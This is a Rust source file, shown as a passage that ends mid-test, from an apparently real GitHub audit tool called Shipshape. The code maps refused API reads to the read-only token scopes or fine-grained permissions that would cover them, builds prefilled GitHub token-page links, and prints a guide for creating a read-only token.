//! What would let a scan read what GitHub refused: the classic scopes or the fine-grained
//! permissions to add. Worded once here for the report's Coverage section, the terminal
//! summary, the `--summary-md` job summary and the warning printed during a scan.
//!
//! The text is plain, with `backticked` spans for commands and names: the report escapes it
//! and turns those spans into `<code>`, the terminal drops the backticks, and the job summary
//! keeps them as code spans. Nothing here is HTML.
//!
//! It also builds links to GitHub's prefilled token pages (`shipshape token`, the README and
//! the report's Coverage section). Those only open a form on github.com; Shipshape never sees
//! the token that comes out of it.

use std::collections::{BTreeMap, BTreeSet};

use crate::github::{self, Permission};
use crate::model::{Gap, Snapshot};

/// GitHub's names for fine-grained permissions, as its token and App settings pages show
/// them, with the kind of permission in brackets because several names (Administration,
/// Secrets, Webhooks) exist for both. From the key names in GitHub's REST API description
/// and the section names of
/// <https://docs.github.com/en/rest/authentication/permissions-required-for-fine-grained-personal-access-tokens>.
const LABELS: &[(&str, &str)] = &[
    ("members", "Members (organization)"),
    ("organization_administration", "Administration (organization)"),
    ("organization_custom_org_roles", "Custom organization roles (organization)"),
    ("organization_custom_properties", "Custom properties (organization)"),
    ("organization_events", "Events (organization)"),
    ("organization_hooks", "Webhooks (organization)"),
    ("organization_projects", "Projects (organization)"),
    ("organization_secrets", "Secrets (organization)"),
    ("organization_self_hosted_runners", "Self-hosted runners (organization)"),
    ("organization_user_blocking", "Blocking users (organization)"),
    ("actions", "Actions (repository)"),
    ("administration", "Administration (repository)"),
    ("contents", "Contents (repository)"),
    ("dependabot_secrets", "Dependabot secrets (repository)"),
    ("deployments", "Deployments (repository)"),
    ("environments", "Environments (repository)"),
    ("issues", "Issues (repository)"),
    ("metadata", "Metadata (repository)"),
    ("pages", "Pages (repository)"),
    ("pull_requests", "Pull requests (repository)"),
    ("repository_custom_properties", "Custom properties (repository)"),
    ("repository_hooks", "Webhooks (repository)"),
    ("secret_scanning_alerts", "Secret scanning alerts (repository)"),
    ("secrets", "Secrets (repository)"),
    ("security_events", "Code scanning alerts (repository)"),
    ("statuses", "Commit statuses (repository)"),
    ("vulnerability_alerts", "Dependabot alerts (repository)"),
    ("workflows", "Workflows (repository)"),
];

/// The read permission each Coverage area needs, for when GitHub's answer did not say
/// (a 404 for something the token cannot see carries no header). Checked against
/// <https://docs.github.com/en/rest/authentication/permissions-required-for-fine-grained-personal-access-tokens>
/// for the endpoint the collector calls. Areas that no permission fixes (ruleset bypass
/// lists, private repositories the token was not given), and the billing reads, which that
/// page does not list, are left out on purpose: an area not listed here gets no name.
const AREA_PERMISSIONS: &[(&str, &str)] = &[
    // Organization
    ("Organization owners", "members"),
    ("Organization members", "members"),
    ("Members without two-factor authentication", "members"),
    ("Members with an insecure two-factor method", "members"),
    ("Outside collaborators", "members"),
    ("Outside collaborators without two-factor authentication", "members"),
    ("Pending invitations", "members"),
    ("Failed invitations", "members"),
    ("Installed GitHub Apps", "organization_administration"),
    ("Organization webhooks", "organization_hooks"),
    ("Organization Actions policy", "organization_administration"),
    ("Organization workflow token defaults", "organization_administration"),
    ("Organization fork pull request settings (private repositories)", "organization_administration"),
    ("Organization fork pull request approval policy", "organization_administration"),
    ("Code security configuration defaults", "organization_administration"),
    // The audit log areas are not here: GitHub lists `GET /orgs/{org}/audit-log` under
    // Administration (organization): read, but on Free and Team no permission helps, so the
    // collector names it on the gap only where the API exists (see `audit_refusal`).
    ("Organization Actions secrets", "organization_secrets"),
    ("Organization self-hosted runners", "organization_self_hosted_runners"),
    ("Organization runner groups", "organization_self_hosted_runners"),
    ("Runner group repository access", "organization_self_hosted_runners"),
    ("Organization allowed actions list", "organization_administration"),
    // The role list is its own permission; who holds each role is read under Members.
    ("Organization roles", "organization_custom_org_roles"),
    ("Organization role assignments", "members"),
    // Enterprise Cloud with SAML single sign-on, organization owners only.
    (crate::checks::AREA_SSO_CREDENTIALS, "organization_administration"),
    // Documented for a GitHub App with Members access; a GraphQL refusal (422) names nothing.
    (crate::checks::AREA_SAML, "members"),
    (crate::checks::AREA_SAML_IDENTITIES, "members"),
    ("Dependabot alerts", "vulnerability_alerts"),
    ("Secret scanning alerts", "secret_scanning_alerts"),
    ("Secret scanning alerts (generic patterns)", "secret_scanning_alerts"),
    ("Secret scanning alerts (bypassed and closed)", "secret_scanning_alerts"),
    ("Code scanning alerts", "security_events"),
    // Repository
    ("Repository settings", "metadata"),
    ("Repository files (workflows, CODEOWNERS, SECURITY.md, Dependabot, Renovate)", "contents"),
    ("Branch protection", "administration"),
    (crate::checks::AREA_FORCE_PUSH_EXEMPT, "administration"),
    ("Repository rulesets", "metadata"),
    ("Deploy keys", "administration"),
    ("Repository webhooks", "repository_hooks"),
    ("Repository collaborators", "metadata"),
    ("Dependabot alert setting", "administration"),
    ("Private vulnerability reporting", "metadata"),
    ("Code scanning setup", "administration"),
    ("Repository Actions policy", "administration"),
    ("Allowed actions list", "administration"),
    ("Workflow token defaults", "administration"),
    ("Repository Actions secrets", "secrets"),
    ("Repository self-hosted runners", "administration"),
    ("Fork pull request approval policy", "administration"),
    ("Fork pull request settings", "administration"),
    ("Deployment environments", "actions"),
];

/// Coverage areas that no scope or permission would let a scan read, with what to do instead.
/// They read public data: GitHub's advisory database, and the repositories and tags of actions.
const NO_TOKEN_FIX: &[(&str, &str)] = &[
    (
        crate::checks::AREA_ACTION_ADVISORIES,
        "Nothing to change on the token: the advisory database needs no permission. If it was not reachable, run the scan again. On GitHub Enterprise Server it only holds what has been synced from GitHub.com; check the actions by hand at github.com/advisories.",
    ),
    (
        crate::checks::AREA_ACTION_REPOS,
        "Nothing to change on the token for a public action. Check the `uses:` reference: the repository may have been renamed, deleted or made private.",
    ),
    (crate::checks::AREA_ACTION_TAGS, "Nothing to change on the token for a public action; run the scan again."),
    (
        crate::checks::AREA_ACTION_VERSIONS,
        "Nothing to change on the token. Use a release tag, or pin a commit that a release tag points at, or compare the version with the advisory by hand.",
    ),
];

/// What to do about a gap in an area no token change fixes; None for other areas.
pub fn no_token_fix(area: &str) -> Option<&'static str> {
    NO_TOKEN_FIX.iter().find(|(a, _)| *a == area).map(|(_, text)| *text)
}

/// What to tell someone whose token looks like the workflow's `GITHUB_TOKEN`, which cannot
/// be given the permissions. That is a likelihood, not a fact (a GitHub App's installation
/// token looks the same; see `github::token_kind`), so `for_an_app`, when given, completes
/// "give the App" for the other case. Starts with "If".
pub fn workflow_token_advice(for_an_app: Option<&str>) -> String {
    let mut text = "If this is the workflow's `GITHUB_TOKEN`, run the scan with a dedicated token in `SHIPSHAPE_TOKEN` instead: the workflow's token only reaches the repository the workflow runs in and cannot be given organization permissions (see Authentication in the Shipshape README).".to_string();
    if let Some(what) = for_an_app {
        text.push_str(&format!(" If it is a GitHub App's token, give the App {what}."));
    }
    text
}

/// A permission's name as GitHub's settings show it. A name Shipshape does not know is
/// shown as GitHub sent it.
pub fn label(key: &str) -> String {
    match LABELS.iter().find(|(k, _)| *k == key) {
        Some((_, label)) => (*label).to_string(),
        None => format!("`{key}`"),
    }
}

/// `Administration (organization): read`
fn permission_text((key, access): &Permission) -> String {
    format!("{}: {access}", label(key))
}

/// Whether a gap is a refusal that a different token could get past, rather than a rate
/// limit, a list too long to read, a file that could not be judged, a temporary failure or
/// data an older snapshot does not hold. A GraphQL error (status 422) counts, since GitHub
/// reports a refused GraphQL read that way; only 403 and 404 get permissions named, in
/// [`gap_permissions`]. A token not yet authorized for single sign-on, and an address outside
/// the organization's IP allow list, are not: no scope or permission changes either.
pub fn is_refusal(gap: &Gap) -> bool {
    let message = gap.message.to_ascii_lowercase();
    gap.message != crate::checks::NOT_IN_SNAPSHOT
        && !message.contains("rate limit")
        && !sso_unauthorized(&message)
        && !ip_not_allowed(&message)
        && !matches!(gap.status, 0 | 200)
        && gap.status < 500
        && no_token_fix(&gap.area).is_none()
}

/// Whether a lowercased GitHub message says the token has not been authorized for the
/// organization's single sign-on ("Resource protected by organization SAML enforcement").
/// Matched on the enforcement wording, so an error that only names a field such as
/// `samlIdentityProvider` is not taken for one.
pub fn sso_unauthorized(message: &str) -> bool {
    message.contains("saml enforcement")
}

/// Whether a lowercased GitHub message says the request came from an address outside the
/// organization's IP allow list ("has an IP allow list enabled, and your IP address is not
/// permitted"). Matched on that wording, so a refusal that only names the allow list, such as
/// one to read the setting itself, is not taken for one.
pub fn ip_not_allowed(message: &str) -> bool {
    message.contains("ip allow list enabled") || message.contains("ip address is not permitted")
}

/// The fine-grained permission sets that would have allowed a refused read, any one of them
/// enough: what GitHub said, or else what the documentation lists for the area. Empty when
/// neither says, or when this is not a refusal a permission fixes.
pub fn gap_permissions(gap: &Gap) -> Vec<Vec<Permission>> {
    if !is_refusal(gap) || !matches!(gap.status, 403 | 404) {
        return Vec::new();
    }
    let said = github::parse_permissions(&gap.needed_permissions);
    if !said.is_empty() {
        return said;
    }
    // GitHub may answer 404 here for an organization without SAML single sign-on of its own,
    // which no permission changes; only a permission GitHub names itself is passed on.
    if gap.status == 404 && gap.area == crate::checks::AREA_SSO_CREDENTIALS {
        return Vec::new();
    }
    AREA_PERMISSIONS
        .iter()
        .find(|(area, _)| *area == gap.area)
        .map(|(_, key)| vec![vec![(key.to_string(), "read".to_string())]])
        .unwrap_or_default()
}

/// `A: read and B: read, or C: read` for permission sets; None when there are none.
pub fn describe(sets: &[Vec<Permission>]) -> Option<String> {
    let sets: Vec<String> =
        sets.iter().filter(|s| !s.is_empty()).map(|s| s.iter().map(permission_text).collect::<Vec<_>>().join(" and ")).collect();
    (!sets.is_empty()).then(|| sets.join(", or "))
}

/// Whether this looks like the Actions workflow's own `GITHUB_TOKEN`.
pub fn workflow_token(snap: &Snapshot) -> bool {
    snap.viewer.token_kind.as_deref() == Some("actions")
}

/// The OAuth scopes of a classic token, or None for a token that reports none.
pub fn classic_scopes(snap: &Snapshot) -> Option<Vec<&str>> {
    let scopes = snap.viewer.scopes.as_deref().filter(|s| !s.trim().is_empty())?;
    Some(scopes.split(',').map(str::trim).filter(|s| !s.is_empty()).collect())
}

/// Whether a classic token's scopes leave out `repo`, so private and internal
/// repositories are hidden from it. An empty list says nothing about the kind of token.
pub fn lacks_repo_scope(scopes: Option<&str>) -> bool {
    scopes.is_some_and(|s| !s.trim().is_empty() && !s.split(',').any(|x| x.trim() == "repo"))
}

/// Whether a scope name is one Shipshape will print in a command. The header it comes from
/// can be replayed from a snapshot file, and a command is something people paste.
fn scope_ok(s: &str) -> bool {
    !s.is_empty() && s.len() <= 40 && s.chars().all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || matches!(c, ':' | '_' | '-'))
}

/// Whether a scope the token has already gives what `wanted` would.
fn covers(has: &str, wanted: &str) -> bool {
    has == wanted
        || (has == "repo" && matches!(wanted, "public_repo" | "security_events" | "repo:status" | "repo_deployment"))
        || (has == "admin:org" && matches!(wanted, "read:org" | "write:org"))
        || (has == "write:org" && wanted == "read:org")
        || (has == "admin:org_hook" && wanted == "read:org_hook")
}

/// The scope to add for a refused read, when GitHub named scopes and the token has none of
/// them. GitHub lists every scope that would do; this picks the narrowest that also reads
/// private repositories.
pub fn missing_scope<'a>(gap: &'a Gap, has: &[&str]) -> Option<&'a str> {
    let accepted: Vec<&str> = gap.needed_scopes.split(',').map(str::trim).filter(|s| scope_ok(s)).collect();
    if accepted.is_empty() || accepted.iter().any(|a| has.iter().any(|h| covers(h, a))) {
        return None;
    }
    // `read:audit_log` only reads; it comes before `admin:org`, which also writes.
    let order = ["security_events", "read:org", "read:audit_log", "admin:org_hook", "admin:org", "repo"];
    Some(order.iter().find(|o| accepted.contains(o)).copied().unwrap_or(accepted[0]))
}

/// `gh auth refresh -s a,b`, with `--hostname` for GitHub Enterprise Server. None when the
/// host in the API URL is not one to put in a command.
pub fn refresh_command(api_url: &str, scopes: &[&str]) -> Option<String> {
    let scopes: Vec<&str> = scopes.iter().copied().filter(|s| scope_ok(s)).collect();
    if scopes.is_empty() {
        return None;
    }
    let list = scopes.join(",");
    // A snapshot without an API root was written against github.com.
    if api_url.is_empty() || github::is_dotcom(api_url) {
        return Some(format!("gh auth refresh -s {list}"));
    }
    let host = github::gh_host(api_url).to_ascii_lowercase();
    let host_ok = !host.is_empty() && host.chars().all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '-' | ':'));
    host_ok.then(|| format!("gh auth refresh --hostname {host} -s {list}"))
}

/// "the `a` scope" or "the scopes `a`, `b`".
fn scope_names(scopes: &[&str]) -> String {
    let names: Vec<String> = scopes.iter().map(|s| format!("`{s}`")).collect();
    match names.as_slice() {
        [one] => format!("the {one} scope"),
        _ => format!("the scopes {}", names.join(", ")),
    }
}

/// How to add scopes, completing "To read what was missed" or "To include them". A classic
/// personal access token is edited on GitHub; `gh auth refresh` only changes the GitHub
/// CLI's own login, so the command says it is for that (an OAuth token can come from
/// another app).
fn add_scopes(kind: Option<&str>, api_url: &str, scopes: &[&str]) -> String {
    match refresh_command(api_url, scopes) {
        Some(cmd) if kind != Some("classic") => format!(", with the GitHub CLI: `{cmd}`"),
        _ => format!(", add {} to the token.", scope_names(scopes)),
    }
}

/// The warning printed as soon as the scan knows the token's scopes, when a classic token
/// lacks `repo`: otherwise the missing private repositories only show at the end.
pub fn repo_scope_warning(scopes: Option<&str>, kind: Option<&str>, api_url: &str) -> Option<String> {
    lacks_repo_scope(scopes).then(|| {
        format!(
            "warning: the token does not have the `repo` scope, so private and internal repositories will be missing from this scan. To include them{}",
            add_scopes(kind, api_url, &["repo"])
        )
    })
}

/// One line for the terminal and the job summary: the scopes or permissions that would let
/// a new scan read what this one was refused. None when there is nothing to name.
pub fn summary_line(snap: &Snapshot) -> Option<String> {
    let refused: Vec<&Gap> = snap.gaps.iter().filter(|g| is_refusal(g)).collect();
    if refused.is_empty() {
        return None;
    }
    let owner = match snap.viewer.role.as_deref() {
        Some(role) if role != "admin" => " Run it as an organization owner too.",
        _ => "",
    };
    if workflow_token(snap) {
        if !refused.iter().any(|g| matches!(g.status, 403 | 404)) {
            return None;
        }
        // Lower case after the colon.
        let advice = workflow_token_advice(permission_list(&refused).as_deref()).replacen("If this", "if this", 1);
        return Some(format!("To read what was missed: {advice}"));
    }
    if let Some(has) = classic_scopes(snap) {
        let mut wanted: Vec<&str> = Vec::new();
        for scope in refused.iter().filter_map(|g| missing_scope(g, &has)) {
            if !wanted.contains(&scope) {
                wanted.push(scope);
            }
        }
        // `admin:org` makes `read:org` redundant, and `repo` makes `security_events` so.
        let mut needed: Vec<&str> = wanted.iter().copied().filter(|w| !wanted.iter().any(|o| o != w && covers(o, w))).collect();
        if needed.is_empty() {
            return None;
        }
        needed.sort_unstable();
        let fix = add_scopes(snap.viewer.token_kind.as_deref(), &snap.api_url, &needed);
        let mut line = format!("To read what was missed{fix}");
        // Scopes that are not read-only are never suggested without saying so.
        let writes: Vec<String> = needed.iter().filter(|s| s.starts_with("admin:")).map(|s| format!("`{s}`")).collect();
        if let Some((last, rest)) = writes.split_last() {
            let names = if rest.is_empty() { last.clone() } else { format!("{} and {last}", rest.join(", ")) };
            let ended = line.ends_with('.');
            line.truncate(line.trim_end_matches('.').len());
            line.push_str(&format!(" ({names} would also let the token make changes, which Shipshape never does)"));
            if ended {
                line.push('.');
            }
        }
        return Some(format!("{line}{owner}"));
    }
    let list = permission_list(&refused)?;
    Some(format!("To read what was missed, give the token (or its GitHub App) {list}.{owner}"))
}

/// `this permission: A: read` or `these permissions: A: read, B: write`, for the refused
/// reads together; None when none can be named. Any one set GitHub offers for a read is
/// enough, so the one asking least is taken; the highest access asked for a permission
/// across reads covers the others.
fn permission_list(refused: &[&Gap]) -> Option<String> {
    let rank = |a: &str| ["read", "write", "admin"].iter().position(|x| *x == a).unwrap_or(0);
    let mut perms: BTreeMap<String, String> = BTreeMap::new();
    for g in refused {
        let least = gap_permissions(g).into_iter().min_by_key(|set| (set.iter().map(|(_, a)| rank(a)).max(), set.len()));
        for (key, access) in least.unwrap_or_default() {
            let slot = perms.entry(key).or_insert_with(|| access.clone());
            if rank(&access) > rank(slot) {
                *slot = access;
            }
        }
    }
    if perms.is_empty() {
        return None;
    }
    let mut named: Vec<(String, String)> = perms.into_iter().map(|(k, a)| (label(&k), a)).collect();
    // Organization permissions first, as GitHub's settings list them.
    named.sort_by_key(|(l, _)| (!l.ends_with("(organization)"), l.clone()));
    let list = named.iter().map(|(l, a)| format!("{l}: {a}")).collect::<Vec<_>>().join(", ");
    let these = if named.len() == 1 { "this permission" } else { "these permissions" };
    Some(format!("{these}: {list}"))
}

/// GitHub's page for a new fine-grained personal access token, which takes the token's
/// details as query parameters ("Pre-filling fine-grained personal access token details
/// using URL parameters" in
/// <https://docs.github.com/en/authentication/keeping-your-account-and-data-secure/managing-your-personal-access-tokens>).
pub const TOKEN_TEMPLATE_BASE: &str = "https://github.com/settings/personal-access-tokens/new";

/// A classic token with `repo` and `read:org`. GitHub does not document these parameters, so
/// every place that shows this link says so. It never asks for `admin:` scopes.
pub const CLASSIC_TOKEN_URL: &str = "https://github.com/settings/tokens/new?scopes=repo,read:org&description=shipshape";

/// The read permissions a token link may ask for: the ones in [`AREA_PERMISSIONS`]. A key
/// reaches a link only from this list, and only as `key=read`, so nothing GitHub (or a
/// replayed snapshot) said is ever copied into a URL.
const TEMPLATE_READ_PERMISSIONS: &[&str] = &[
    "members",
    "organization_administration",
    "organization_custom_org_roles",
    "organization_hooks",
    "organization_secrets",
    "organization_self_hosted_runners",
    "metadata",
    "contents",
    "administration",
    "secrets",
    "repository_hooks",
    "actions",
    "vulnerability_alerts",
    "secret_scanning_alerts",
    "security_events",
];

/// At most 40 characters, GitHub's limit for `name`.
const TEMPLATE_NAME: &str = "shipshape-read-only";
/// At most 1024 characters, GitHub's limit for `description`. The link cannot choose the
/// repositories, so the token page itself carries the reminder.
const TEMPLATE_DESCRIPTION: &str = "Read-only audit by Shipshape. Choose All repositories below.";
/// Days until the token expires. Never `none`.
const TEMPLATE_EXPIRES_IN: u32 = 7;

/// A link to GitHub's prefilled token page.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct TokenTemplate {
    pub url: String,
    /// An organization was given but is not a GitHub login, so the link leaves the resource
    /// owner for the person to choose.
    pub org_left_out: bool,
}

/// Whether `s` has the shape of a GitHub user or organization login: 1 to 39 ASCII letters,
/// digits and single hyphens, not starting or ending with one.
pub fn is_github_login(s: &str) -> bool {
    (1..=39).contains(&s.len())
        && s.chars().all(|c| c.is_ascii_alphanumeric() || c == '-')
        && !s.starts_with('-')
        && !s.ends_with('-')
        && !s.contains("--")
}

/// Percent-encode everything but RFC 3986's unreserved characters.
pub(crate) fn percent_encode(s: &str) -> String {
    let mut out = String::with_capacity(s.len() * 3);
    for b in s.bytes() {
        if b.is_ascii_alphanumeric() || matches!(b, b'-' | b'.' | b'_' | b'~') {
            out.push(b as char);
        } else {
            out.push_str(&format!("%{b:02X}"));
        }
    }
    out
}

/// Every read permission Shipshape uses: the keys of [`AREA_PERMISSIONS`] that are on the
/// allowlist (all of them; a test keeps it so).
pub fn full_read_set() -> BTreeSet<&'static str> {
    AREA_PERMISSIONS.iter().map(|(_, key)| *key).filter(|k| TEMPLATE_READ_PERMISSIONS.contains(k)).collect()
}

/// The link to a new fine-grained token with read access to `perms` (keys off the allowlist
/// are dropped), a 7-day expiry and, when `org` is a valid login, that organization as the
/// resource owner.
pub fn token_template_url(perms: &BTreeSet<&str>, org: Option<&str>) -> TokenTemplate {
    let mut url =
        format!("{TOKEN_TEMPLATE_BASE}?name={}&description={}", percent_encode(TEMPLATE_NAME), percent_encode(TEMPLATE_DESCRIPTION));
    let org_left_out = match org {
        Some(o) if is_github_login(o) => {
            url.push_str(&format!("&target_name={o}"));
            false
        }
        Some(_) => true,
        None => false,
    };
    url.push_str(&format!("&expires_in={TEMPLATE_EXPIRES_IN}"));
    for key in TEMPLATE_READ_PERMISSIONS.iter().filter(|k| perms.contains(*k)) {
        url.push_str(&format!("&{key}=read"));
    }
    TokenTemplate { url, org_left_out }
}

/// The allowlisted read permissions that would let a new token read the refused areas. A
/// gap counts only when one of the permission sets that would allow it is all reads off the
/// allowlist; a gap that needs write or admin, or a permission Shipshape does not use, adds
/// nothing.
pub fn gap_read_permissions(gaps: &[Gap]) -> BTreeSet<&'static str> {
    let mut keys = BTreeSet::new();
    for g in gaps {
        let mappable = gap_permissions(g)
            .into_iter()
            .filter(|set| set.iter().all(|(k, a)| a == "read" && TEMPLATE_READ_PERMISSIONS.contains(&k.as_str())));
        if let Some(set) = mappable.min_by_key(Vec::len) {
            for (k, _) in set {
                keys.extend(TEMPLATE_READ_PERMISSIONS.iter().find(|a| **a == k));
            }
        }
    }
    keys
}

/// The token link for the report's Coverage section and the permissions that would fill its
/// gaps; None for the workflow's own token (see [`workflow_token_advice`]), for a GitHub App's
/// token (its permissions are set on the App, and the gap table already says so), for a host
/// other than github.com, or when no refused area maps to a read permission. The link asks for
/// every read permission Shipshape uses, not only the missing ones, because it makes a new
/// token rather than changing the one this scan used.
pub fn coverage_template(snap: &Snapshot) -> Option<(TokenTemplate, BTreeSet<&'static str>)> {
    // A snapshot without an API root was written against github.com.
    let dotcom = snap.api_url.is_empty() || github::is_dotcom(&snap.api_url);
    let app = matches!(snap.viewer.token_kind.as_deref(), Some("installation" | "app-user"));
    if workflow_token(snap) || app || !dotcom {
        return None;
    }
    let missing = gap_read_permissions(&snap.gaps);
    if missing.is_empty() {
        return None;
    }
    let org = snap.org.get("login").and_then(|v| v.as_str());
    Some((token_template_url(&full_read_set(), org), missing))
}

/// What `shipshape token ORG` prints, and a warning for standard error when `org` is not a
/// login. Plain text; `org` is shown only once it has passed [`is_github_login`].
pub fn token_guide(org: &str) -> (String, Option<String>) {
    let template = token_template_url(&full_read_set(), Some(org));
    let warning = template.org_left_out.then(|| {
        "warning: that is not a GitHub organization login, so the link leaves out the resource owner; choose the organization on the page.".to_string()
    });
    let (whose, owner, scan) = if template.org_left_out {
        (String::new(), "the organization".to_string(), "shipshape scan ORG".to_string())
    } else {
        (format!(" for {org}"), org.to_string(), format!("shipshape scan {org}"))
    };
    let mut labels: Vec<String> = full_read_set().iter().map(|k| label(k)).collect();
    labels.sort_by_key(|l| (!l.ends_with("(organization)"), l.clone()));
    let permissions: String = labels.iter().map(|l| format!("     - {l}: read\n")).collect();
    let text = format!(
        "Create a read-only fine-grained token{whose} on github.com:

  {url}

The link only opens GitHub's token page with the details filled in. Shipshape never sees the token.

  1. Open the link while signed in to GitHub. It fills in the name, a {days}-day expiry and
     these read-only permissions:
{permissions}  2. Check that Resource owner is {owner}.
  3. Under Repository access, choose All repositories (or the repositories to audit). The
     link cannot choose them, and private repositories the token is not given are left
     out of the scan.
  4. Generate the token and copy it.
  5. Give it to Shipshape without putting it in your shell history, then scan:
       read -rs SHIPSHAPE_TOKEN && export SHIPSHAPE_TOKEN
       {scan}

Before you scan:
  - A token reads only what the account that creates it can read. Organization settings,
    secrets and webhooks need an organization owner to create it.
  - By default an organization owner must approve each fine-grained token. Until then the
    token reads only public resources, so a member's scan would show little. A token
    created by an organization owner is approved straight away.
  - Owners can cap how long tokens may live or block personal access tokens altogether. If
    GitHub refuses the expiry or the organization, that is why.
  - GitHub documents no fine-grained permission for the billing reads, so the paid security
    features may still show as not read.
  - On GitHub Enterprise Cloud, Administration (organization): read also reads the audit log
    (ORG-007, IAM-012). For a classic token add the read-only read:audit_log scope.
  - This is for github.com. For GitHub Enterprise Server, create the token on your server.

A classic token instead, with the repo and read:org scopes (this link is not documented by
GitHub; it may change):

  {classic}

A classic token with repo can also write to every repository you can write to; the
fine-grained token above can only read.
",
        url = template.url,
        days = TEMPLATE_EXPIRES_IN,
        classic = CLASSIC_TOKEN_URL,
    );
    (text, warning)
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::Viewer;

    fn snap(scopes: Option<&str>, kind: Option<&str>, gaps: Vec<Gap>) -> Snapshot {
        Snapshot {
            api_url: "https://api.github.com".into(),
            viewer: Viewer {
                login: "robin_fictional".into(),
                role: Some("admin".into()),
                scopes: scopes.map(str::to_string),
                token_kind: kind.map(str::to_string),
            },
            gaps,
            ..Default::default()
        }
    }

    fn gap(area: &str, status: u16, scopes: &str, permissions: &str) -> Gap {
        Gap {
            area: area.into(),
            status,
            message: "Resource not accessible".into(),
            needed_scopes: scopes.into(),
            needed_permissions: permissions.into(),
            ..Default::default()
        }
    }

    #[test]
    fn the_audit_log_asks_for_the_read_only_scope() {
        // `read:audit_log` only reads, so it is named before `admin:org`, which also writes.
        let mut audit =
            Gap { area: "Audit log".into(), status: 403, needed_scopes: "admin:org, read:audit_log".into(), ..Default::default() };
        assert_eq!(missing_scope(&audit, &["repo", "read:org"]), Some("read:audit_log"));
        // No permission is guessed from the area: on Free or Team none would help.
        assert_eq!(describe(&gap_permissions(&audit)), None);
        audit.needed_permissions = "organization_administration=read".into();
        assert_eq!(describe(&gap_permissions(&audit)).as_deref(), Some("Administration (organization): read"));
    }

    #[test]
    fn labels_follow_github_settings() {
        assert_eq!(label("organization_administration"), "Administration (organization)");
        assert_eq!(label("administration"), "Administration (repository)");
        assert_eq!(label("members"), "Members (organization)");
        assert_eq!(label("security_events"), "Code scanning alerts (repository)");
        assert_eq!(label("vulnerability_alerts"), "Dependabot alerts (repository)");
        // Unknown names are shown as GitHub sent them, not guessed at.
        assert_eq!(label("organization_new_thing"), "`organization_new_thing`");
    }

    #[test]
    fn the_header_wins_and_the_area_map_is_the_fallback() {
        // What GitHub said, all alternatives.
        let said = gap("Organization webhooks", 403, "", "pull_requests=read,contents=read; issues=read,contents=read");
        assert_eq!(
            describe(&gap_permissions(&said)).unwrap(),
            "Pull requests (repository): read and Contents (repository): read, or Issues (repository): read and Contents (repository): read"
        );
        // A 404 carries no header: the documented permission for the area.
        let hooks = gap("Organization webhooks", 404, "", "");
        assert_eq!(describe(&gap_permissions(&hooks)).unwrap(), "Webhooks (organization): read");
        let keys = gap("Deploy keys", 403, "", "");
        assert_eq!(describe(&gap_permissions(&keys)).unwrap(), "Administration (repository): read");
        // A malformed header is no answer; the area map still is.
        let junk = gap("Outside collaborators", 403, "", "<b>");
        assert_eq!(describe(&gap_permissions(&junk)).unwrap(), "Members (organization): read");
        // Neither: nothing is guessed.
        for g in [
            gap("Private repositories", 403, "", ""),
            gap("Ruleset bypass lists", 403, "", ""),
            gap("Use of GitHub Secret Protection (billing)", 403, "", ""),
        ] {
            assert!(gap_permissions(&g).is_empty(), "{}", g.area);
        }
        // Not a refusal a permission fixes.
        let mut limited = gap("Organization webhooks", 403, "", "organization_hooks=read");
        limited.message = "API rate limit exceeded until 12:00 UTC".into();
        assert!(gap_permissions(&limited).is_empty());
        assert!(gap_permissions(&gap("Organization webhooks", 502, "", "")).is_empty());
    }

    #[test]
    fn public_data_gaps_are_not_blamed_on_the_token() {
        for area in ["Actions advisory database", "Action repositories", "Action release tags", "Action versions"] {
            assert!(!is_refusal(&gap(area, 404, "", "")), "{area}");
            assert!(no_token_fix(area).is_some_and(|t| t.starts_with("Nothing to change on the token")), "{area}");
        }
    }

    #[test]
    fn every_mapped_area_is_one_the_collector_names() {
        // Areas are written in the collector or as `AREA_` constants beside the checks.
        let source = [include_str!("collect.rs"), include_str!("checks/mod.rs")].concat();
        for (area, key) in AREA_PERMISSIONS {
            assert!(source.contains(&format!("\"{area}\"")), "{area} is not a Coverage area");
            assert!(!label(key).starts_with('`'), "{key} has no label");
        }
    }

    #[test]
    fn sso_authorizations_need_read_access_only() {
        let refused = gap(crate::checks::AREA_SSO_CREDENTIALS, 403, "", "");
        assert_eq!(describe(&gap_permissions(&refused)).as_deref(), Some("Administration (organization): read"));
        assert_eq!(gap_read_permissions(&[refused]), BTreeSet::from(["organization_administration"]));
        // A 404 can mean no SAML single sign-on of the organization's own: no permission is
        // guessed for it, only one GitHub names.
        let not_found = gap(crate::checks::AREA_SSO_CREDENTIALS, 404, "", "");
        assert!(gap_permissions(&not_found).is_empty());
        assert!(gap_read_permissions(&[not_found]).is_empty());
        let named = gap(crate::checks::AREA_SSO_CREDENTIALS, 404, "", "organization_administration=read");
        assert_eq!(describe(&gap_permissions(&named)).as_deref(), Some("Administration (organization): read"));
        let linked = gap(crate::checks::AREA_SAML_IDENTITIES, 403, "", "");
        assert_eq!(describe(&gap_permissions(&linked)).as_deref(), Some("Members (organization): read"));
        // GitHub accepts either scope; the one that cannot write is named.
        let classic = gap(crate::checks::AREA_SSO_CREDENTIALS, 403, "admin:org, read:org", "");
        assert_eq!(missing_scope(&classic, &["repo"]), Some("read:org"));
        assert_eq!(missing_scope(&classic, &["repo", "read:org"]), None, "an owner is what is missing, not a scope");
    }

    #[test]
    fn the_readme_lists_every_mapped_permission() {
        let readme = include_str!("../README.md");
        for (_, key) in AREA_PERMISSIONS {
            let row = format!("| {}: read |", label(key));
            assert!(readme.contains(&row), "README Authentication has no row for {row}");
        }
        // The README's token link asks for exactly the permissions Shipshape uses, read only,
        // and leaves the resource owner to the reader.
        let link = token_template_url(&full_read_set(), None).url;
        assert!(readme.contains(&format!("]({link})")), "README Authentication has no link {link}");
        let start = readme.find(TOKEN_TEMPLATE_BASE).unwrap();
        let in_readme = &readme[start..start + readme[start..].find(')').unwrap()];
        let query = in_readme.split_once('?').unwrap().1;
        let read: BTreeSet<&str> = query.split('&').filter_map(|p| p.strip_suffix("=read")).collect();
        assert_eq!(read, full_read_set());
        assert!(!query.contains("target_name") && !query.contains("=write") && !query.contains("=admin"), "{query}");
        // The classic link is labelled as undocumented.
        assert!(readme.contains(&format!("]({CLASSIC_TOKEN_URL}) (not documented by GitHub; it may change)")));
    }

    #[test]
    fn every_template_permission_is_allowlisted_and_read_only() {
        for (_, key) in AREA_PERMISSIONS {
